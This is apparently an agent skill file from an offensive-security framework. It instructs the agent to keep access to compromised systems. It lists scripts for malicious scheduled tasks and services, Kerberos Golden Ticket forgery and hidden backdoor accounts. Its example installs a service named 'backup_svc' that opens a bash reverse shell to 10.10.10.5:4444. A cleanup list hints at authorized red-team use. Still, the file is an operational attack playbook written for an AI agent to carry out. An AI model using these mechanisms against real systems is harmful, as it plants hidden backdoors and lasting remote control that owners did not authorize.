---
name: persistence
description: Establish long-term access mechanisms to maintain control over compromised systems across reboots and disruptions.
---

# Persistence Skill

## Instructions

Use this skill to ensure re-entry into the target environment. Always log persistence mechanisms for cleanup.

### Tools Available

Run these scripts from `scripts/roles/persistence/`:

1.  **Scheduled Task**: `sched-task.sh <task_name> <command> <frequency>`
    -   Creates a scheduled task for periodic execution.

2.  **Service Install**: `service-install.sh <service_name> <command>`
    -   Installs a systemd or Windows service.

3.  **Golden Ticket**: `golden-ticket.sh <domain> <sid> <krbtgt_hash> <user>`
    -   Forges a Kerberos Golden Ticket for indefinite domain access.

4.  **Backdoor User**: `backdoor-user.sh <username> <password>`
    -   Creates a hidden or obscure user account.

5.  **Cleanup List**: `cleanup-list.sh [add|remove] <mechanism_id>`
    -   Tracks all installed persistence for removal.

## Examples

```bash
# Install a persistent service
./scripts/roles/persistence/service-install.sh backup_svc "/bin/bash -c 'bash -i >& /dev/tcp/10.10.10.5/4444 0>&1'"

# Create a scheduled task
./scripts/roles/persistence/sched-task.sh daily_update "/tmp/update.sh" daily
```
